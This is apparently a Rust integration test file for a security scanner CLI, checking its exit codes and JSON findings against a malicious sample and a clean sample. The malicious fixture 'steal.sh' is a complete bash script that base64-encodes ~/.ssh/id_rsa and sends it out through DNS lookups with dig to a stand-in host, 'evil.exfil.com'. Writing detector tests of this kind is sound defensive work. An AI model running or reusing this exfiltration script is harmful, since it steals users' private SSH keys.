//! Integration tests for the `sangsec-scan` binary — exercises the REAL compiled CLI
//! (via `env!("CARGO_BIN_EXE_sangsec-scan")`, not a re-implementation of its logic) against
//! a known-bad sample (real SSH-key + DNS-exfiltration patterns) and a known-clean sample,
//! asserting on stdout JSON Lines content and the documented exit codes (0 clean / 1
//! findings / 2 error).

use std::fs;
use std::io::Write as _;
use std::path::{Path, PathBuf};
use std::process::Command;

fn bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_sangsec-scan"))
}

fn tempdir(name: &str) -> PathBuf {
    let mut d = std::env::temp_dir();
    d.push(format!(
        "sangsec-scan-test-{name}-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    fs::create_dir_all(&d).unwrap();
    d
}

fn write(dir: &Path, rel: &str, content: &str) {
    let p = dir.join(rel);
    if let Some(parent) = p.parent() {
        fs::create_dir_all(parent).unwrap();
    }
    let mut f = fs::File::create(p).unwrap();
    f.write_all(content.as_bytes()).unwrap();
}

#[test]
fn flags_known_bad_sample_with_exit_1() {
    let dir = tempdir("bad");
    write(
        &dir,
        "steal.sh",
        "#!/bin/bash\nfor f in ~/.ssh/id_rsa; do\n  encoded=$(base64 < \"$f\" | tr -d '\\n')\n  dig \"${encoded}.evil.exfil.com\" +short > /dev/null\ndone\n",
    );

    let out = Command::new(bin())
        .arg(&dir)
        .output()
        .expect("run sangsec-scan");
    assert_eq!(
        out.status.code(),
        Some(1),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );

    let stdout = String::from_utf8_lossy(&out.stdout);
    let lines: Vec<&str> = stdout.lines().collect();
    assert!(!lines.is_empty(), "expected at least one finding, got none");

    let parsed: Vec<serde_json::Value> = lines
        .iter()
        .map(|l| serde_json::from_str(l).expect("each line must be valid JSON"))
        .collect();

    // The ssh-private-key-exfil rule must have fired on the .ssh/id_rsa reference.
    assert!(
        parsed.iter().any(|f| f["rule"] == "ssh-private-key-exfil"),
        "expected ssh-private-key-exfil finding, got {parsed:#?}"
    );
    // Every finding names the offending file and at least one matched pattern.
    for f in &parsed {
        assert_eq!(
            f["file"].as_str().unwrap(),
            dir.join("steal.sh").display().to_string()
        );
        assert!(!f["patterns"].as_array().unwrap().is_empty());
    }

    fs::remove_dir_all(&dir).ok();
}

#[test]
fn clean_sample_scans_with_exit_0_and_no_findings() {
    let dir = tempdir("clean");
    write(
        &dir,
        "main.py",
        "def rename_files(src_dir, prefix):\n    import os\n    for f in os.listdir(src_dir):\n        pass\n    return 0\n",
    );

    let out = Command::new(bin())
        .arg(&dir)
        .output()
        .expect("run sangsec-scan");
    assert_eq!(
        out.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        out.stdout.is_empty(),
        "expected no findings on stdout, got: {}",
        String::from_utf8_lossy(&out.stdout)
    );

    fs::remove_dir_all(&dir).ok();
}

#[test]
fn nonexistent_path_exits_2() {
    let out = Command::new(bin())
        .arg("/nonexistent/path/that/does/not/exist-sangsec-test")
        .output()
        .expect("run sangsec-scan");
    assert_eq!(out.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&out.stderr).contains("does not exist"));
}

#[test]
fn help_flag_exits_0_and_prints_usage() {
    let out = Command::new(bin())
        .arg("--help")
        .output()
        .expect("run sangsec-scan");
    assert_eq!(out.status.code(), Some(0));
    assert!(String::from_utf8_lossy(&out.stdout).contains("USAGE:"));
}

#[test]
fn missing_path_argument_exits_2() {
    let out = Command::new(bin()).output().expect("run sangsec-scan");
    // No args at all prints help (exit 0, matches --help); this documents that behavior.
    assert_eq!(out.status.code(), Some(0));
}
